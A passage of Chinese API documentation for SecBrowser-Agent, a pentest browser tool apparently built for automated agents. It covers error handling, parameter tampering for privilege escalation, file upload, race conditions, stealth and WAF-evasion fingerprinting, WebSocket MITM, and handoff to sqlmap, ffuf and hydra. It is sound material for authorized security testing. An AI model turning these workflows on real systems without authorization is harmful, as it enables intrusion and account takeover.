- 传了 `host` 但该主机无任何捕获数据 → `PRECONDITION`（hint：先 navigate 并完成一次捕获）
- `deepScan:true` 仅更彻底扫描已捕获的 JS 源码内容，仍然不发起任何新请求。

典型工作流：`browser.navigate {"url":"http://127.0.0.1:8901/pikachu"}` →（产生流量后）`recon.fingerprint {"host":"127.0.0.1"}` → 直接拿到 server/technology/cms/jsLibs/waf 等结构化结论，无需逐条手写正则。

## Agent 控制

| 方法 | params | 说明 |
|---|---|---|
| `agent.pause` | `{}` | 暂停 |
| `agent.resume` | `{}` | 恢复 |
| `agent.terminate` | `{}` | 终止 |
| `agent.setThrottle` | `{"enabled":true,"baseMs":500,"maxMs":8000,"strategy":"expo\|fixed","perHost":false}` | **全局限流退避**：作用于 `repeater.send` 与 `browser.navigate`——响应 429/503/带 Retry-After 时自动退避重试（最多 `maxRetries=3` 次），返回增 `throttled/retries/waitedMs`；等待=min(Retry-After 秒, maxMs) 按策略（expo=指数、fixed=固定）；（续见本节末尾条目） |
| `agent.health` | `{}` | **进程健康探针（keepalive/监督/崩溃分析）**：`{ok,pid,uptime_sec,version,headless,keepalive,packetCount}`；`keepalive=true` 表示本次启动带 `--keepalive-monitor`（监督进程在管）；崩溃取证链路：boot.log（%LOCALAPPDATA%\SecBrowser-Agent\boot.log）+ WER LocalDumps（%LOCALAPPDATA%\SecBrowser-Agent\wer-dumps\*.dmp）——进程异常消失时先看这两处，不要凭空猜竞态 |
| `agent.stealth.reset` | `{"tabId":"可选，缺省=当前标签"}` | **S10 stealth 关闭开关**：撤销该标签的 `Page.addScriptToEvaluateOnNewDocument` 注册（精确移除 identifier）并刷新页面，`agent.fingerprint` 复核应回 `stealth:false`/`canvasRandomized:false`/native toDataURL；幂等——无注册时 `cleared:false` + 提示，不报错；对已加载文档本身无追溯效果（靠刷新换新文档），也不影响其他标签 |
| `agent.setRedaction` | `{"pii":true,"mask":"partial\|full","patterns":[...]}` | **PII 合规打码**：作用于 `browser.packetDetail` 请求/响应体、`repeater.send.responseBody`、`evidence.export` curl 行体；`mask:"partial"`=保留前 3 后 4（默认）/`"full"`=全打码；`patterns`=自定义正则（默认内置手机/身份证/邮箱/银行卡）；返回 `{ok,pii,mask,patternCount,hint}`，`pii:false` 关闭并回合规提示 |
| `agent.setSession` | `{"name":"ledgerA"}` | **P2-d 会话作用域**（2026-10-13）：设定后入册的包带 `Session` 戳（≤64 字符；省略/空串=清除）；`evidence.export {sessionId}` 按此过滤——防多台账会话共用 agent 时 req# 串轮；此前入册的包保持原 Session 不变；返回 `{ok,session,hint}` |
| `agent.setResponseLimit` | `{"maxResponseBytes":2097152}` | **P0-2 响应体硬上限**（2026-10-14）：`ReplayEngine` 流式读取，超限停止读取不进 JSON 通道；clamp 64KB..512MB（默认 2MB）；`repeater.send` 超限回 `truncated:true`+`hashScope:"truncated"`+`warn`（respSha256 基于已读部分，台账须校验 hashScope）；返回 `{ok,maxResponseBytes,hint}` |
| `agent.getResponseLimit` | `{}` | **P0-2 查询当前硬上限**：`{ok,maxResponseBytes}` |
| `agent.setStorePersistence` | `{"enabled":true,"path":"可选","bodyHashOnly":true,"restore":false}` | **P0-1 store 持久化**（2026-10-14）：`Add()` 同步 append JSONL（失败不打断入册，`writeFailures` 计数）；`bodyHashOnly:true`（默认）体只存 sha256（省盘防 PII 落盘），`false`=全文+RedactPii 同口径打码；`restore:true` 从 JSONL 恢复包进内存回 `restoredCount`；`enabled:false` 关闭；`agent.status.storePersist` 一屏可见（关闭时不出现该键）；默认关闭零开销；返回 `{ok,enabled,path,bodyHashOnly,restored?,restoredCount?,writeFailures?,hint}` |
| `agent.getStorePersistence` | `{}` | **P0-1 查询持久化状态**：`{ok,enabled,path?,bodyHashOnly?,restoredCount?,lastRestoredId?,writeFailures?}` |
| `agent.connect` | `{"host":"127.0.0.1","port":18888,"timeoutMs":5000}` | **P1-c 轻量 TCP 探测**（2026-10-13）：`verdict=open\|refused\|timeout\|dns_fail\|error` + `ms`/`resolved`/`hint`；refused=RST 明确拒绝（重试无用），timeout=SYN 无应答（本机防火墙静默丢弃关端口亦此态，应重试）；宽松超时默认 5s（本机 refused 常 ~2s 才到，navigate 预检 1.5s 会误判 timeout，见 known-issues #24）；独立探测不导航 |

### 上表方法说明（长文，按需阅读）

- `agent.setThrottle` —— `baseMs` 0..60000（默认 500）、`maxMs` 0..300000（默认 8000）、`perHost`=按 host 独立速率；**默认 disabled（不回归）**；`agent.status` 增 `throttle` 快照；`ratelimit.probe` 探测到限流后默认自动启用退避并写入 perHostState——**`autoFeed:false` 是 `ratelimit.probe` 的参数（见其签名），`agent.setThrottle` 不接受 autoFeed，传了被静默忽略**
  - **逐字段 patch 语义**：五个字段都是可选，**不传（或传 `null`）= 不改**；**传了就必须合法**——值类型错（如 `baseMs:"abc"`）报 `INVALID_ARGS` 并回显字段名与期望类型，不再「静默不生效却回 `ok:true`」。**退避没开成功而你以为开了，比根本不设更要命**：它是唯一会让后续请求继续顶着 429 往前冲的配置。

## 逻辑漏洞测试助手（表单参数篡改/文件上传/竞态）

这组接口用于在浏览器真实上下文里构造逻辑漏洞 PoC：篡改隐藏字段、权限参数、切换角色、上传任意文件、并发竞争，并在请求离站前拦截查看/改写。

**典型工作流（以越权参数篡改为例）**
1. `browser.navigate` 到目标页，`browser.getDom` 看表单结构；
2. `browser.getAttributes` 读取隐藏的 `id`/`token`/`role` 字段；
3. `browser.setAttribute` 篡改（`role=admin`、`id=别人的`、`csrf=...`）；`browser.select` 切到管理员选项；`browser.check` 勾上本应禁用的项；
4. `browser.fill`/`browser.uploadFile` 填值或设置上传文件；
5. 开拦截看真实请求：`packet.intercept.setEnabled`+`setBreakpoints`，触发提交后 `packet.intercept.get` 看 body，确认篡改已生效；再用 `packet.intercept.forward` 改写后放行；
6. 不改浏览器、直接发：`repeater.send`/`repeater.race` 或 `browser.replay` 复现/并发。

**竞态条件（Race Condition）**
- `repeater.race` 并发发同一请求 `count` 次，对比返回差异（如连续领券、余额是否多扣），无需浏览器介入，适合纯 API 级并发。

**文件上传漏洞**
- `browser.uploadFile` 通过 CDP 直接给 `<input type=file>` 赋值，可传任意扩展名/内容文件，再 `browser.submit` 提交，配合 `packet.intercept.get` 观察 multipart 体，用于测试任意文件上传/类型绕过。

> 这些接口都运行在带真实 Cookie/存储的浏览器会话中；与 `match.replace`、`packet.intercept.forward`、`cookie.set`、`storage.set` 组合即可覆盖 IDOR、越权、参数篡改、Mass Assignment、竞态、文件上传等常见逻辑漏洞的验证。

## 错误处理

> **重试判据（先分类，再决定重不重试）**：一句话——同一请求用同样参数再发一次，结果会不会不同。**不会不同就是确定性失败**，重试只是烧掉请求预算，并给对方的 WAF 计数添砖。
>
> | 形态 | 判定 | 处置 |
> |---|---|---|
> | 429 / 503 / `Retry-After` / `TARGET_TIMEOUT` | 可退避 | 退避重试（`agent.setThrottle` ≤3 次；未开时 500ms 起指数退避） |
> | `INVALID_ARGS` / `EVAL_SYNTAX` / `EVAL_ERROR` / `UNKNOWN_METHOD` | 确定性失败 | **禁止重试**：改参数/改方法/改脚本后**单次**重发 |
> | `-32603` 且消息含 `cannot unmarshal` / `InvalidCast` | 确定性失败 | **禁止重试**——参数类型错。**当前构建已在 RPC 边界做形态放宽**（`RpcArgs` 的 `TryInt`/`TryLong`/`TryDouble` 接受数字字符串、整值小数；`TryBool` 接受 `0/1`），故 `packetDetail.id="26"` 这类**不再报 -32603**。仍撞到本条＝①跑的是旧构建，或②值根本不是数字（`"abc"`）——看 `-32602` 的 `hint` 里「期望 X，实际 Y」，改参数后**单次**重发 |
> | `PERMISSION` / `TAB_NOT_FOUND` / `NOT_FOUND` / `STATE` | 确定性失败 | 禁止原样重试：换标签 id / 换实体 / 先满足前置条件后再发 |
> | `TARGET_UNREACHABLE`（dns_fail / refused） | 确定性失败 | 禁止重试：换目标，或记 `blocked(不可达)` 收口 |
> | 403 且 `blockClass:"app"` | **不是错误，是证据** | 禁止重试、禁止绕过——转取证（越权 403 本身就是结论） |
>
> 两条硬纪律：①**RPC 层失败是「返回 `_rpc_error` 而非抛异常」**——只写 `try/except` 会把失败当成功一路跑下去（曾使 6/6 头 diff 静默变「不可用」）。每次调用都显式判 `ok` / `error` / `code` 三个字段；②**同一错误码在同一轮出现 ≥3 次 = 停下来看参数**，不是加大重试次数——对方拒绝的是这个请求本身，不是频率。
>
> 参数形态口径：**形态放宽、合法性不放宽**——`"26"` 当 26 用（省掉调用方逐个 `int()`），但 `"2.5"` 传 int、`"true"` 传 int 仍报 `INVALID_ARGS` 并回显实际值。故**不要为了「保险」自己写类型转换**，那会在边界之外再造一套判定。

- 返回 `error` 字段：`code=-32602` 参数错误，`-32603` 内部错误；标签相关新增 `PERMISSION`（标签归属不明，拒绝关闭/批量关闭）、`TAB_NOT_FOUND`（id 不存在）、`NO_RECENT_TAB`（无可重开）。
- **`-32602` 的语义化错误码（`data.code`）——调用方据此决定行动，不要只看 `-32602`**：
  | `data.code` | 含义 | 调用方该做什么 |
  |---|---|---|
  | `PARAM_MISSING` | 缺必填参数 / 该给的没给 | **补上参数**重试同一条请求（如 `packetDetail` 不传 `id`） |
  | `INVALID_ARGS` | 给了但类型/取值非法（字符串数字不在此列，已被宽松接受） | **改这个值**（格式/范围/枚举），不要原样重发 |
  | `NOT_FOUND` | 实体不存在（未找到数据包 / 会话 / 项目） | **换 id / 重新抓包**，补参无意义 |
  | `UNSUPPORTED` | 操作/状态不被支持（不支持 / 不允许 / 非法状态） | **换方法或先满足前置条件** |
  | `PARAM_CONFLICT` | 多个互斥参数同时给 | 去掉冲突项，只留一个 |
  - ⚠️ 历史实现把一切 `ArgumentException` 都标成 `PARAM_MISSING`，会让「未找到」被误当成「缺参数」而无限补参重试。现已按语义拆分；若仍收到 `PARAM_MISSING` 但提示是「未找到」，那是旧版本，升级 Agent 即可。
  - `JSON_PARSE`（`-32700`）与 `UNKNOWN_METHOD`（`-32602`，`data.deprecatedCode:"PARAM_MISSING"`）语义不变。
- **未知方法**：`UNKNOWN_METHOD`（JSON-RPC -32602），`message` 原样回显方法名，`data.didYouMean[]` 给编辑距离相近方法（≤3 个）、`data.deprecatedCode:"PARAM_MISSING"`、`data.hint` 指向 `rpc.methods`；写错方法名不再只回裸 -32603。
- **`browser.navigate` 连通性错误**：`TARGET_UNREACHABLE`（dns_fail/refused，不可重试）与 `TARGET_TIMEOUT`（transient_failure，应重试）；两者都带 `data.deprecatedCode:"TARGET_UNREACHABLE"`（兼容旧判读）与 `data.diagnostics:{verdict,dnsResolved,attempts}`。⚠️ 部分主机防火墙**静默丢弃全部 SYN（不回 RST）**，不存在的端口表现为 timeout 而非 refused——`verdict=refused` 在此类环境不可注入（详见 [known-issues.md](known-issues.md)）。
- **`browser.eval` 失败码**：`EVAL_SYNTAX`（带 line/column）、`EVAL_TIMEOUT`（15s 未兑现或挂起 Promise 被 GC）、`EVAL_ERROR`（运行时异常）、`EVAL_PROMISE_UNSUPPORTED`（CDP 通道不可用且 awaitPromise:true，抛错不回退）；`JSON_PARSE`（HTTP 层非法 JSON，`-32700`，data 含 context/suspects/line/column，P3）。
- 错误带 `data` 诊断：`{agentState, onLoginPage, currentUrl}`。
- "Agent 当前已暂停" → 通常是显式 pause，用 `agent.resume` 恢复。
- `browser.click/fill` 元素不存在返回 `NO_ELEMENT`；`fill` 超 maxlength 返回 `TRUNCATED`。
- 服务无响应 → 先确认 SecBrowser-Agent 应用已启动。
- `recon.fingerprint` 等 recon 方法在缺参数/缺前置时会返回字符串码 `PARAM_MISSING`（缺 `host` 或当前无会话）/`PRECONDITION`（该 host 无捕获数据），并带 `hint` 字段说明怎么凑齐条件。
> 登录页：Agent 可随时操作任意页面（含密码字段），`onLoginPage` 仅作观察，不暂停、不拦截。

## PowerShell 封装示例

```powershell
function Invoke-SecAgent($method, $paramsJson = '{}') {
  $body = @{ jsonrpc = '2.0'; id = 1; method = $method; params = (ConvertFrom-Json $paramsJson) } | ConvertTo-Json -Depth 5
  (Invoke-WebRequest -Uri 'http://127.0.0.1:8890/' -Method POST -Body $body -ContentType 'application/json' -UseBasicParsing).Content
}
# Invoke-SecAgent 'browser.packetList' '{"filter":"api"}'
```

## 已知边界（尚未内置，按需取舍）

- **时间窗口重放（P1-5）**：已在宏里覆盖——`sign`/`request` 之间用 step `delayMs`（或独立 `sleep` 步）等待 N 秒再重放，即可打优惠/OTP 时效逻辑，无需新 RPC。
- **白盒联动 / 请求→源码行映射（P2-6）已实装**（2026-10-13 二进制实测）：`whitebox.index`/`whitebox.map` 按仓库路径建索引（文件内容+路由注解），把黑盒请求映射到 handler 文件:行→参数用法行→SQL 执行点三级 callChain；`source.*`（响应体索引）保持原定位不变。`request.url` 全 URL 与路径两种传法均已支持（#23 已修复，见 known-issues）。
- **分布式竞态（P2-8）已实装**（2026-10-13 实测 self 腿）：`race.distributed` 本机作协调节点，`total` 拆分为本机 self 腿 + `workers`（远程 Agent 节点 URL 数组）多腿，barrier 同时释放；`repeater.race`（单机并发，上限 64）保留。多机 workers 腿需第二节点环境才能实测。
- **测试数据播种（P2-9）已实装**（2026-10-13 实测门控与分发）：`seed.setEnabled` 全局开关（默认关，未启用时 `seed.run` 抛错）；`seed.run` 按 `steps`（内联请求序列）经 ReplayEngine 向 `target` 发请求造数；`recipe` 为**文件加载**（`%LocalAppData%\SecBrowser\seed-recipes\<name>.json`，内含 steps），非内置预设。

## 已知限制与绕过

> **已知问题清单见 [known-issues.md](known-issues.md)**：环境限制（本机防火墙静默丢包→`refused` 不可注入）、行为边界与故障注入注意事项集中维护，开测前先过一遍。

- ~~**302 重定向链在抓包列表折叠为最终 URL**~~ **已修复**：`browser.navigate` 返回完整 `redirectChain:[{requestLine,status,location,isCrossHost}]`（无重定向为 null）；`packetList`/`packetDetail` 每包带 `isRedirectHop`，最终落点包的 `packetDetail` 携带同源链（见「抓包与数据包」表）。旧绕过（用 `repeater.send` 自构原始 302）仅在不需要链上下文时仍可用。
- **优先用原生 HTTP 重放，而非浏览器自动化**：对于"回显型"目标（pikachu 等反射/存储 XSS、回显型 SQLi、上传回显、SSRF 回显），`repeater.send` / `intruder.run` / `idr.*` 直接发 HTTP 比驱动浏览器更可靠、可重复、可编排。浏览器自动化（fill/click/submit）只用于"必须走前端逻辑/JS 渲染"的场景（如 SPA 表单、前端签名），且**现在会做生效校验**（fill 回读比对、click/submit 校验元素存在与是否产生新请求，失败即返回 `ok:false`+原因，不再静默假装成功）。
- **文件上传**：已内置 `files[]`/`fields[]` 自动组 multipart，或用原生 `body` 透传。需要"前端偷偷改了文件名/MIME/加字段"的绕过时，先看 `browser.packetDetail` 抓真实包，再用 `repeater.send` 复刻并微调。
- **无状态跨请求关联**：已内置 Cookie jar（自动存 `Set-Cookie`、后续同 host 自动带、返回 `setCookies`），并支持 `extract` + `{{var}}` 注入做请求间关联。仍建议在关键链路上用 `repeater.send` 显式 `cookie` 字段，避免依赖隐式 jar。
- **WS 观察 + 内建 MITM**：`ws.*` 只读观察；内建 `ws.mitm.*`（setEnabled 起本地中继 + `ws.intercept.list/get/forward/drop`）已实装（2026-10-13 实测中继端口与拦截列表，端到端截帧需 CEF 代理+WS 页面）；外链改帧亦可走 `--proxy` + mitmproxy/Burp（见上节；TLS/JA3 指纹对抗同链路，端到端步骤见 [fingerprint_bypass_playbook.md](fingerprint_bypass_playbook.md)）。
- **TLS / 证书**：`cert.setIgnoreErrors` 仅用于授权靶机自签证书，不要对公网站点滥用。
- **非交互无窗口站环境**：CEF 浏览器子进程可能无法创建，导致浏览器侧 RPC 不可用，但 HTTP 重放链路（`repeater`/`idr`/`intruder`/`ratelimit`）不受影响。启动脚本 `launch.ps1` 会在 RPC 起不来时给出明确原因与绕过建议。
- **限流退避**：`agent.setThrottle` 默认关闭；`ratelimit.probe` 探测到限流后默认自动启用退避（`autoFeed` 是 probe 的参数，默认 true；`autoFeed:false` 保持纯探测——`agent.setThrottle` 本身不接受 autoFeed，实测传了静默忽略）；退避只覆盖 `repeater.send`/`browser.navigate`，`intruder.run` 仍用自己的 `autoThrottle`。
- **stealth**：只做 webdriver/chrome.runtime/2D canvas 扰动；**JA3/TLS、HTTP/2 指纹、WebGL 不可仿真（CEF 内无控制点，`tlsJa3` 恒 null）**——TLS/JA3 指纹对抗的端到端绕行（mitmproxy+uTLS+`--proxy`+JA3 前后对比验证）见 [fingerprint_bypass_playbook.md](fingerprint_bypass_playbook.md)；stealth 关闭开关：显式 `stealth:false` 导航或 `agent.stealth.reset`（撤销注册+刷新，对已加载文档无追溯）；外部 WAF 真实挑战页验收以本地 `browser.devtools.send` 强制 `webdriver:true` 后的 hint 正反向替代（见 known-issues）。
- **headless（--headless OSR）**：无窗口环境兜底启动模式——navigate/repeater/send/eval/packet 全量可用，**`browser.screenshot` 不可用**（显式 `SCREENSHOT_HEADLESS_UNSUPPORTED`，无空图假成功）；`agent.fingerprint` 的 headlessLikelihood=high 为真实环境判读（windowless 确属 headless），非误报；非交互会话兜底链路见 SKILL.md §0.1（launch.ps1 自动降级），真实非交互会话端到端验收待有管理员/密码的环境执行。
- **extractParams**：返回为 wrapper `{ok,scope,count,params[]}`（**非建议签名的裸数组**）；词表+数值启发只做"疑似"标注，误报/漏报需人工复核。

## 能力索引（白盒/竞态/播种/WS/盲注/GraphQL/handoff）

> **状态标注（2026-10-13 二进制实测修正）**：本节每条标注 `状态`。F1–F4 原标「规划中」系**文档漂移**——部署二进制（2026-10-11 15:30 构建）已实装，`rpc.methods` 均可见且实测可调（各条状态行附实测范围与未覆盖项）；当前无「规划中」项。若调用返回 `UNKNOWN_METHOD`，先核对二进制构建时间（`launch.ps1` 所见 exe 路径）是否早于 2026-10-11。

### F1 白盒联动：请求 -> 源码行映射
> **状态：已实装**（2026-10-13 实测：index/map 全链路——索引 1 文件 1 路由；map 传路径 `/api/item?id=1` 回 `file:line`+callChain[route→param:id→sql 带 snippet]。**2026-10-13 P1 修复**：`StripSchemeHost` 剥离 scheme+host，全 URL 与路径两种传法 file/line/callChain 三项一致，known-issues #23 已修复）。
- `whitebox.index` params `{repoPath, lang?="php", force?=false}` -> `{ok,cached,files,symbols,routes,indexedAt}`。按语言扩展名建索引（文件内容 + 路由注解 @Get/@PostMapping/app.get(...)），结果按 repoPath 缓存（目录 mtime 失效）。
- `whitebox.map` params `{repoPath, request:{method,url}, force?}` -> `{ok,file,line,routes,callChain,paramsFound}`。先用 URL 路径匹配框架路由定位 handler 文件:行；再按请求参数名在 handler 内定位用法行；并在 handler 附近补一个 SQL 执行点作为调用链提示。
  - 说明：lang 支持 php/js/java/py；file 为相对仓库路径，callChain 给出 route -> param -> sql 的源码定位链，便于直接打开编辑器跳转。

### F2 分布式竞态（多机 barrier）
> **状态：已实装**（2026-10-13 实测 self 腿：`total=1` 回 `{ok,total,sent,workers,selfCount,perWorker,groups:[{source:"self",...}]}`；多机 workers 腿未实测——需第二节点）。
- `race.distributed` params `{url, method?="GET", body?, headers?, total?=200, workers?=[...], countPerWorker?}` -> `{ok,total,sent,workers,selfCount,perWorker,groups:[{source,count,results:[{status,error,timeMs,body}]}]}`（实测形态；**2026-10-13 P1**：MethodCatalog 原登记 `{requests,nodes}` 系参数名漂移，已按实际读取修正为 `{url,method,body,total,headers,workers,countPerWorker}`，返回字段同步补齐——`rpc.methodSchema("race.distributed")` 与本行一致）。
  - 本机作为协调节点，把 total 个并发请求拆分给 workers（远程 Agent 节点 URL 数组）与本机共同发起，并用 barrier 尽量同时释放以放大竞态窗口。
  - 说明：需要其它机器上也运行 SecBrowser-Agent 并暴露 HTTP 接口；纯本机场景也可只靠 total 做单点并发。配合 repeater.send 高并发或 Intruder 更易复现。

### F3 测试数据播种（可插拔 recipe）
> **状态：已实装**（2026-10-13 实测：setEnabled 开关与门控、seed.run 参数校验与分发；recipe 文件加载与端到端造数未实测——需授权目标）。
- `seed.setEnabled` params `{enabled:bool}` -> `{ok,enabled}`。全局开关，默认关；未启用时 `seed.run` 抛 `seed 未启用`。
- `seed.run` params `{target, recipe?="", steps?=[...]}` -> `{ok,target,recipe,created:[{ok,status,error,body}]}`。`steps` 为**内联请求序列**（每步经 ReplayEngine 向 target 实发，返回逐条 status/body 截 1000）；`recipe` 为**文件加载**：`%LocalAppData%\SecBrowser\seed-recipes\<recipe>.json`（内含 steps），文件不存在报错。造数写入目标自身接口，仅限授权目标。
  - **预设库（2026-10-13 P2-b）**：已落盘 9 个模板——`user`/`order`/`coupon`（2 步：grant+receive）/`points`/`invite`/`withdraw`/`redpack`/`vip`/`address`，覆盖国内 SRC 高频业务态；字段为目标通用形态（`userId`/`amount` 等），实测 coupon/redpack 文件加载+分发通过（test_server 404 证路径），**端到端造数仍需按授权目标改字段**（recipe 文件可直接编辑）。
  - 说明：相当于内置 Faker；type 支持常见类型（email/phone/idcard/name/company/...）。

### F4 内建 WebSocket MITM
> **状态：已实装**（2026-10-13 实测：`ws.mitm.setEnabled{enabled:true}` 起本地中继并真实监听（默认 8892），`ws.intercept.list` 回 `{enabled,held,items}`，`setEnabled{false}` 端口释放）。端到端截帧/改帧（页面 ws:// 经 CEF 代理进中继、held 帧 forward/drop 改写）未实测——需 CEF 代理 + 带 WS 的页面；外链绕行（`--proxy`+mitmproxy/Burp）仍可用。
- `ws.mitm.setEnabled` params `{enabled:bool, port?=8892, intercept?=true}` -> 开启后通过 CEF 代理把页面 ws:// 流量引到本地中继（默认 ws://127.0.0.1:8892），按需拦截帧。
- `ws.intercept.list` `{}` -> `{count, items:[{id,url,direction,opcode,payloadPreview,held}]}`。
- `ws.intercept.get` `{id}` -> 完整帧内容。
- `ws.intercept.forward` `{id, payload?}` -> 放行（可选改包后转发）；`ws.intercept.drop` `{id}` -> 丢弃该帧。
- `ws.inject` `{connId, dir, payload}` -> 向活跃连接注入帧（`toUpstream` / `toClient`）。
- `ws.rule.add` `{find, replace, dir, isRegex}` / `ws.rule.list` / `ws.rule.clear` -> WS 收发帧自动替换规则，无需开 intercept。
  - 说明：拦截在本地中继，浏览器侧看到的是中继转发的流量；wss:// 需在本地做 TLS 终止后作为 ws:// 中继。要求运行环境启用 CEF 代理。

### F5 盲注自动基线 Diff
> 状态：已实装。
- `diff.autoBaseline` params `{request, samples?=5, ignorePatterns?=[regex...], compareWith?}` -> `{ok,baselineStable,stableLineCount,ignorePatternsApplied,ignoredNoise,deviations:{added,removed}}`。
  - 先对 request 连发 samples 次取响应，过滤 ignorePatterns 后得到稳定行集合作为基线；再把 compareWith（缺省同 request，即注入/扰动后的请求）的响应与基线逐行 diff，只报真正偏离的行，抑制时间/随机数等噪声。

### F6 响应 grep 前置过滤
> 状态：已实装。
- 加到现有 `repeater.send` / `intruder.run` 的可选参数：
  - `match?`（关键字/正则）：命中只回命中片段，省 token；只要传了 `match`，响应就不再包含整包响应体。
  - `matchContext?`：匹配作用域，接受**字符串或 int**。`responseBody`(=0) / `responseHeaders`(=1) / `status`(=2) / `request`(=3)，缺省 `responseBody`。
  - `matchScope?`：匹配方式，`contains`(=0) / `regex`(=1)，缺省 `contains`。
  - `contextLines?`：命中行上下文字数行数（缺省 2，最大 50）。
- 返回：`matched`（是否命中）、`hits`（命中行 ± contextLines 的片段数组）、`grepContext`（结构化 `[{lineNo,text,isMatch}]`）、`truncated`（未命中时为 true，表示已截断整包）。
- 验收：`matchContext:"responseBody"` 字符串不崩溃；`matchContext:1`+`match:"Content-Type"` -> `matched:true`；`matchContext:2`+`match:"200"`/`"OK"` -> true；`matchContext:3` 匹配请求字段 -> true。未命中时 `hits` 为空、不回整包。

### F7 智能限速
> 状态：已实装。
- 加到现有 `intruder.run` 的可选参数：`autoThrottle?:bool`、`throttleMarginMs?:int`。开启后遇到 429/503 自动退避（优先用 Retry-After，否则 +throttleMarginMs，默认 200ms），降低被 WAF/风控封禁的概率。

### F8 GraphQL 自省 + 构造
> 状态：已实装。
- `graphql.introspect` params `{url, headers?, method?}` -> 成功 `{ok,types:[{name,fields:[{name,type}]}],queries,mutations}`；**非 GraphQL 端点或解析失败返回结构化** `{ok:false,error:"...",isGraphql:false}`（不抛 -32603）。
- `graphql.build` params `{operation?="query", type, fields:[...], args?:{...}}` -> `{ok,body,variables}`，根据字段生成可直接交给 repeater.send 的请求模板。

### F9 原生 handoff 到 CLI 工具
> 状态：已实装。
- `handoff.tool` params `{tool:"sqlmap"|"ffuf"|"hydra", target:{method,url,headers?,body} | {packetId:N}, mode?="detect", extra?:{...}, timeoutMs?=300000}` -> `{ok,tool,exitCode,stdout,stderr,cmd,proved}`。
  - 直接调用 C:\Tools 下已部署的 sqlmap/ffuf/hydra（不再经过浏览器），mode="detect" 时只做探测验证取证据；extra 透传工具专属参数（hydra 需 {user,passlist,service}，为安全起见仅允许白名单参数，禁止 --sql-shell 等交互式/危险参数）。
  - 说明：sqlmap 若给 target 为请求对象会自动带 --data/-H；ffuf 默认用内置 common.txt 词表；hydra 需要 extra.passlist 密码本路径。

> 运行环境要求：F2（分布式）多机腿需要各节点均部署 Agent 并暴露 HTTP 接口；F4（WS MITM）端到端截帧需要启用 CEF 代理且本机可达中继端口；F9 需要 C:\Tools 下存在 sqlmap/ffuf/hydra。**F1–F4 均已实装**（2026-10-13 二进制实测，范围见各条状态行）。

## Token 节流（增强）

### N1 全局 token 经济开关（默认已开启）
- `agent.setEconomy` params `{enabled:bool, maxBodyLen?:int(默认512), maxHeadersLen?:int(默认512), stripCookieValues?:bool(默认true), stripBase64?:bool(默认true), defaultFields?:string[]}` -> `{ok,enabled,effective:{maxBodyLen,stripBase64,defaultFields,maxHeadersLen,stripCookieValues}}`。
- `agent.getEconomy` -> `{ok,enabled,effective}`（`effective` 同含 `maxHeadersLen`/`stripCookieValues` 新字段）。
- **默认即为开启**：进程启动默认值 `Economy.Enabled=true`、`MaxBodyLen=512`、`MaxHeadersLen=512`、`StripBase64=true`、`StripCookieValues=true` 已生效，无需开局调用；进程重启后维持开启。仅当确需全量/关闭才显式 `agent.setEconomy {enabled:false}`（或更激进阈值如 `maxBodyLen:256`）。
- 开启后：`repeater.send`/`intruder.run`/`browser.packetDetail` 响应体一律先截断到 `maxBodyLen`；`browser.screenshot.data` 置 `null` 并落盘（返回 `savedPath`）。显式 `includeBody:true` 或传 `match` 不受 `defaultFields` 限制；`bodyMaxLen:0` 意图为「per-call 显式取全」——**已实装（2026-10-14 P1-1）**：N1 开启时 `EffectiveMaxBody(0)` 恒返回 0（0 优先于全局 MaxBodyLen），传 0 真正取全不截断（实测 PASS）。仍可用 `agent.setEconomy {enabled:false}` 关全局。
- ① `maxHeadersLen`（默认 512）——开启后 `browser.packetDetail` 请求/响应头**值**自动截到该长度（与显式 `headersMaxLen` 取较小值），防 603-cookie 巨型头撑爆；② `stripCookieValues`（默认 true）——开启后 `cookie.list` 的 `value` 置 `"<len:N>"` 占位（保留 name/domain/path/secure/httpOnly/sameSite/expires），真值显式 `{"includeValue":true}`，与 `reconSummary` 不回值口径一致。兼容：`maxHeadersLen`/`stripCookieValues` 不传按默认值生效（`setEconomy {"stripCookieValues":false}` 可关占位）；`setEconomy {enabled:false}` 才退回头与 cookie 全量原状。

### O1 repeater.send / repeater.race body opt-in
- 新增 `includeBody?:bool`（默认 false：不回 responseBody）、`bodyMaxLen?:int`（0=不截断，已实装 2026-10-14 P1-1：0 优先于 N1 全局值）。不传 `includeBody` 时返回不含 `responseBody`（开 N1 后更严格）；`includeBody:true, bodyMaxLen:300` 截断到 300 + `truncated:true`。`setCookies` 始终保留。

### O5 intruder.run 异常优先
- 新增 `baselineStatus?:int`、`baselineLength?:int`、`onlyAnomalies?:bool`、`previewMaxLen?:int(默认120)`。
- `onlyAnomalies:true` 时 `results` 只含状态码或长度偏离基线的行；全部相同则 `results:[]` + `summary.allBaseline:true`。`summary` 始终回（statusCounts/lengthStats）。`includeBody:false`（或开 N1）时逐行 `preview`/`hits` 置空。

### O3 browser.getDom 范围裁剪
- 新增 `root?:string`（CSS 选择器，只回该子树）、`pick?:string[]`（只回子集如 ["inputs"]）、`textMaxLen?:int`。未选字段为 null/空。

### O6 agent.reconSummary
- params `{includeStorage?:bool, includeRecentPackets?:int, includeForms?:bool}` -> `{ok,status:{state,onLoginPage,currentUrl,packetCount},cookies:{count,names[]},session:bool,tabs,storageKeys?,recentPackets?,forms?}`。一次 RPC 替代 status+cookie.list+eval，直接给 `session` 布尔结论，不回 cookie 值。
- `includeForms:true` 附 `forms:[{action,method,hasFormhash,hasCsrfToken,inputNames[]}]`——**不回 input value**（只回 name 列表，≤30 个/表单）；`hasFormhash`（name 含 formhash）与 `hasCsrfToken`（name 匹配 csrf|xsrf|_token|authenticity_token|requestverificationtoken|antiforgery）一次给出"有无 form / 有无 token"，CSRF 开局审计替代 `browser.eval` 两跳。兼容：不传 `includeForms` 返回体不变（无 `forms` 字段）。

### O2 browser.packetDetail 截断
- 新增 `bodyMaxLen?:int`、`headersMaxLen?:int`、`skipRequestBody?:bool`。
  - `bodyMaxLen`：**per-call 优先**——传值直接作为截断上限（不与全局 `economy.maxBodyLen` 取小）；`0` = 显式取全（优先级高于全局，见 §O1/P1-1）；省略才用 `economy.maxBodyLen`（默认 512）。
  - `headersMaxLen`：与 `economy.maxHeadersLen` **取较小值**生效；`0`/省略 = 用全局默认 512。
  - `skipRequestBody:true` 只回响应侧。
  - 响应体带 `Content-Encoding`（gzip/deflate/br）时**先解压再截断**，回 `bodyDecodeError`（解压失败，body 置空不抛异常）/`bodyTruncated`/`bodyFullLen`（解压后完整长度）；`bodyOmitted`/`bodyMaxLenEffective`/`bodyTruncatedBy` 与 `repeater.send` 同口径（见 §O1）。

### O4 source.readFile 行范围
